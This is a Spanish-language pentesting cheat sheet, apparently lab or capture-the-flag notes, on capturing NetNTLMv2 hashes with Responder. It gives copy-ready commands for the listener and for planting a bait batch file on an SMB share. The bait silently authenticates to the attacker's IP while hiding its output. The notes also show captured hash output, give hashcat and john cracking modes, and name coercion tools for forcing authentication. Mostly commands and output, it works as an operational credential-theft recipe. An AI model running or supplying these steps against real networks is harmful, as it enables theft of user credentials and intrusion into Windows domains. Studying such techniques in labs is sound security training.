# Responder — capturar hashes NTLM

Captura de hashes NetNTLMv2 con Responder obligando a los servicios a autenticar contra nuestra máquina.

## 14. Capturar hashes NTLM con Responder

Sirve para cuando **no tienes credenciales** pero sí sabes que algún servicio va a tocar un recurso: lo obligas a autenticar contra tu máquina y te quedas con su hash NetNTLMv2.

**Copia rápida:**

```
responder -I tun0
```

```bat
@echo off
dir \\TU_IP\share >nul 2>&1
```

---

**1 · Escucha** (la interfaz del túnel/VPN en Kali):

```
responder -I tun0
```

- Deja LLMNR y NBT-NS en **ON** por defecto y responde a cualquier consulta de nombre de red.
- Los hashes caen en `/usr/share/responder/logs/` (por ejemplo `SMB-NTLMv2-SSP.txt`).

**2 · Forzar la autenticación.** La forma más fácil, si hay un compartido al que un servicio lee/escribe cada poco (en PROXY era `svc.scanner`, que recorría `IT-Shared` cada 2 minutos), es dejarle un cebo:

```
smbclient //<IP>/<recurso> -N
smb: \> put cebo.bat
```

Y el cebo solo necesita apuntar a tu IP, descartando la salida para pasar desapercibido:

```bat
@echo off
dir \\TU_IP\share >nul 2>&1
```

Cuando el servicio lo procese, la conexión SMB vuelve a Responder y aparece:

```
[SMB] NTLMv2-SSP Client   : <IP de la víctima>
[SMB] NTLMv2-SSP Username : <DOMINIO>\<usuario>
[SMB] NTLMv2-SSP Hash     : <usuario>::<DOMINIO>:...
```

**3 · Con ese hash hay dos caminos:**

- **Crackearlo offline** → `hashcat -m 5600` o `john --format=netntlmv2` (ver `Hashcat.md` y `John the Ripper.md`).
- **Relayarlo** → preparar el relay antes de provocar la autenticación.

> Herramientas que fuerzan la autenticación de una máquina (coerción) cuando no hay servicio que rastree un compartido: `petitpotam`, `printerbug`, `spoolsample`. Recuerda que el antivirus de Windows se lleva estos binarios: descárgalos dentro de la VM.

> Si el escaneo muestra `message signing: enabled and required` en SMB, el **relay SMB no va a funcionar** (como en PROXY): en ese caso solo queda el cracking offline.
